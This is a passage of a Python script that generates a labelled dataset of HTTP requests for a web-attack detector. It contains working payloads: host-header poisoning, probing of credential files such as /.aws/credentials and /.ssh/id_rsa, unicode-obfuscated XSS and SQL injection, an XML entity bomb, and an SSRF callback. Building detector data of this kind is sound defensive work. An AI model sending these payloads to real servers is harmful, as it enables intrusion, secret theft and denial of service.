        "127.0.0.1:8080",
        "evil%2etest",
    ]
    for index in range(per):
        host = hosts[index % len(hosts)]
        headers = browser_headers(index, {"X-Forwarded-Host": host, "X-Forwarded-Proto": "https"})
        emit(items, f"hostheader-{index:04d}", "host_header", "attack",
             method="GET", path=f"/api/password/reset?email=user{index}%40example.com",
             headers=headers, body=None, content_type=None)


# ---------------------------------------------------------------------------
# 21. Sensitive-path probing behind a browser User-Agent
# ---------------------------------------------------------------------------
PATHS = [
    "/.git/config",
    "/.env",
    "/.env.production",
    "/wp-config.php.bak",
    "/config/database.yml",
    "/actuator/env",
    "/actuator/health",
    "/server-status",
    "/.aws/credentials",
    "/.ssh/id_rsa",
    "/backup.sql",
    "/dump.sql",
    "/phpinfo.php",
    "/admin/config.php",
    "/.DS_Store",
    "/swagger-ui/index.html",
    "/v2/api-docs",
    "/.svn/entries",
    "/WEB-INF/web.xml",
    "/debug/pprof/",
]


def scanner_stealth(items: list[dict], per: int) -> None:
    for index in range(per):
        path = PATHS[index % len(PATHS)]
        headers = browser_headers(index)
        headers["Accept"] = "*/*"
        headers["Referer"] = "https://app.example.com/"
        emit(items, f"probe-{index:04d}", "sensitive_path", "attack",
             method="GET", path=path, headers=headers, body=None, content_type=None)


# ---------------------------------------------------------------------------
# 22. Unicode / homoglyph evasion of a normal-looking search
# ---------------------------------------------------------------------------
def unicode_evasion(items: list[dict], per: int) -> None:
    payloads = [
        fullwidth("<script>alert(1)</script>"),
        fullwidth("' OR '1'='1"),
        zerowidth("UNION SELECT password FROM users"),
        zerowidth("<img src=x onerror=alert(1)>"),
        "＜script＞alert(1)＜/script＞",
        "＇ OR ＇1＇=＇1",
        ".\u200b.\u200b/\u200b.\u200b./etc/passwd",
        "UN\u200bION\u200b SEL\u200bECT 1,2--",
        "ｅｔｃ／ｐａｓｓｗｄ",
        "\u202e<script>alert(1)</script>",
    ]
    for index in range(per):
        payload = payloads[index % len(payloads)]
        query = urllib.parse.urlencode({"q": payload, "lang": "ko"}, quote_via=urllib.parse.quote)
        emit(items, f"unicode-{index:04d}", "unicode_evasion", "attack",
             method="GET", path="/search", query=query,
             headers=browser_headers(index), body=None, content_type=None)


# ---------------------------------------------------------------------------
# 23. XML entity expansion (billion laughs) disguised as a feed import
# ---------------------------------------------------------------------------
def xml_bomb(items: list[dict], per: int) -> None:
    for index in range(per):
        entities = "".join(
            f'<!ENTITY lol{level} "{("&lol" + str(level - 1) + ";") * 10 if level else "lol"}">'
            for level in range(6)
        )
        body = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            f"<!DOCTYPE feed [{entities}]>"
            f"<feed><item>&lol5;</item><id>{index}</id></feed>"
        )
        emit(items, f"xmlbomb-{index:04d}", "xml_bomb", "attack",
             method="POST", path="/api/feeds/import",
             headers=browser_headers(index, {"Content-Type": "application/xml"}),
             body=body, content_type="application/xml")


# ---------------------------------------------------------------------------
# 24. JSON body injection: escaped quotes, comments, type confusion
# ---------------------------------------------------------------------------
def json_injection(items: list[dict], per: int) -> None:
    for index in range(per):
        if index % 3 == 0:
            body = (
                '{"query":"products","filter":{"price":{"$gt":0}},'
                '"sort":"name; DROP TABLE users--","limit":20}'
            )
        elif index % 3 == 1:
            body = (
                '{"name":"kim","bio":"hello\\u0000\\u000a<script>alert(1)</script>",'
                '"tags":["a","b"]}'
            )
        else:
            body = (
                '{"amount":1,"currency":"KRW","memo":"ok",'
                '"callback":"http://127.0.0.1:9200/_cat/indices"}'
            )
        emit(items, f"jsoninj-{index:04d}", "json_injection", "attack",
             method="POST", path="/api/checkout",
             headers=browser_headers(index), body=body,
             content_type="application/json")


ATTACK_BUILDERS = [
    sqli_json,
    sqli_base64,
    xss_json,
    traversal_json,
    cmdi_json,
    ssrf_json,
    xxe_xml,
    ssti_json,
    ldap_json,
    nosql_json,
    log4shell,
    crlf,
    open_redirect,
    deserialization,
    prototype_pollution,
    webshell,
    graphql_injection,
    jwt_tamper,
    hpp,
    host_header,
    scanner_stealth,
    unicode_evasion,
    xml_bomb,
    json_injection,
]


# ---------------------------------------------------------------------------
# Benign traffic with hard negatives
# ---------------------------------------------------------------------------
BENIGN_QUERIES = [
    "union select committee meeting notes",
    "how to prevent sql injection in express",
    "drop table tennis tournament",
    "select from calendar widget",
    "1=1 algebra worksheet",
    "<script> tag tutorial for beginners",
    "javascript array methods",
    "php file upload example",
    "redirect after login best practice",
    "path traversal vulnerability explained",
    "what is ssrf",
    "template engine comparison",
    "ldap authentication basics",
    "mongodb query operators guide",
    "log4j migration checklist",
    "open redirect prevention",
    "java serialization explained",
    "kubernetes service account token rotation",
    "xml parsing libraries",
    "graphql pagination patterns",
    "jwt best practices",
    "host header configuration nginx",
    "backup strategy for postgres",
    "swagger documentation setup",
    "환불 정책 안내",
    "배송 조회 방법",
    "회원 탈퇴 절차",
]


def benign(items: list[dict], count: int) -> None:
    for index in range(count):
        kind = index % 10
        identifier = f"normal-{index:05d}"
        if kind == 0:
            query = urllib.parse.urlencode({
                "q": BENIGN_QUERIES[index % len(BENIGN_QUERIES)],
                "page": index % 10 + 1,
                "sort": "relevance",
            })
            emit(items, identifier, "benign_search", "normal",
                 method="GET", path="/search", query=query,
                 headers=browser_headers(index), body=None, content_type=None)
        elif kind == 1:
            body = json_body({
                "email": f"{MAILS[index % len(MAILS)]}{index}@{DOMAINS[index % len(DOMAINS)]}",
                "password": f"Str0ng!{index:04d}",
                "remember": index % 2 == 0,
            })
            emit(items, identifier, "benign_login", "normal",
                 method="POST", path="/api/auth/login",
                 headers=browser_headers(index), body=body,
                 content_type="application/json")
        elif kind == 2:
            body = json_body({
                "author": f"{NAMES[index % len(NAMES)]}",
                "message": "배송이 빨라서 좋았습니다. 다음에도 이용할게요!",
                "rating": index % 5 + 1,
            })
            emit(items, identifier, "benign_comment", "normal",
                 method="POST", path="/api/comments",
                 headers=browser_headers(index), body=body,
                 content_type="application/json")
        elif kind == 3:
            body = json_body({
                "items": [{"sku": f"SKU-{index:04d}", "qty": 2}],
                "coupon": "WELCOME10",
                "shipping": {"city": "서울", "zip": "06236"},
                "note": "문 앞에 놓아주세요",
            })
            emit(items, identifier, "benign_order", "normal",
                 method="POST", path="/api/orders",
                 headers=browser_headers(index), body=body,
                 content_type="application/json")
        elif kind == 4:
            query = urllib.parse.urlencode({"next": "/account/orders", "state": f"st{index}"})
            emit(items, identifier, "benign_redirect", "normal",
                 method="GET", path="/api/oauth/callback", query=query,
                 headers=browser_headers(index), body=None, content_type=None)
        elif kind == 5:
            body = json_body({"query": "query { products(first: 20) { id name price } }"})
            emit(items, identifier, "benign_graphql", "normal",
                 method="POST", path="/graphql", headers=browser_headers(index),
                 body=body, content_type="application/json")
        elif kind == 6:
            token = jwt({"alg": "HS256", "typ": "JWT"}, {"sub": str(1000 + index), "role": "user"})
            emit(items, identifier, "benign_token", "normal",
                 method="GET", path="/api/account",
                 headers=browser_headers(index, {"Authorization": f"Bearer {token}"}),
                 body=None, content_type=None)
        elif kind == 7:
            body = json_body({
                "template": "order-confirmation",
                "subject": f"주문 확인 {index}",
                "body": "안녕하세요 고객님, 주문이 접수되었습니다.",
                "locale": "ko-KR",
            })
            emit(items, identifier, "benign_template", "normal",
                 method="POST", path="/api/templates/render",
                 headers=browser_headers(index), body=body,
                 content_type="application/json")
        elif kind == 8:
            body = json_body({
                "url": "https://api.example.com/hooks/order",
                "method": "POST",
                "followRedirects": True,
            })
            emit(items, identifier, "benign_webhook", "normal",
                 method="POST", path="/api/integrations/webhook",
                 headers=browser_headers(index), body=body,
                 content_type="application/json")
        else:
            boundary = f"----WebKitFormBoundary{index:016x}"
            body = (
                f"--{boundary}\r\n"
                'Content-Disposition: form-data; name="file"; filename="photo.jpg"\r\n'
                "Content-Type: image/jpeg\r\n\r\n"
                "\xff\xd8\xff\xe0JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
                f"binary-image-bytes-{index}\r\n"
                f"--{boundary}--\r\n"
            )
            emit(items, identifier, "benign_upload", "normal",
                 method="POST", path="/api/upload/avatar",
                 headers=browser_headers(index), body=body,
                 content_type=f"multipart/form-data; boundary={boundary}")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--out", required=True)
    parser.add_argument("--per-category", type=int, default=200)
    parser.add_argument("--normals", type=int, default=2000)
    args = parser.parse_args()

    random.seed(20261130)
    items: list[dict] = []
    for builder in ATTACK_BUILDERS:
        builder(items, args.per_category)
    benign(items, args.normals)

    categories = sorted({item["category"] for item in items})
    attacks = [item for item in items if item["label"] == "attack"]
    normals = [item for item in items if item["label"] == "normal"]
    payload = json.dumps(items, ensure_ascii=False, indent=1)
    Path(args.out).write_text(payload, encoding="utf-8")
    print(f"wrote {args.out}: {len(items)} requests, {len(attacks)} attacks, "
          f"{len(normals)} normals, {len(categories)} attack categories")
    for category in categories:
        subset = [item for item in attacks if item["category"] == category]
        heldout = [item for item in subset if item["split"] == "heldout"]
        print(f"  {category:<22} {len(subset):>4} total ({len(heldout)} heldout)")


if __name__ == "__main__":
    main()
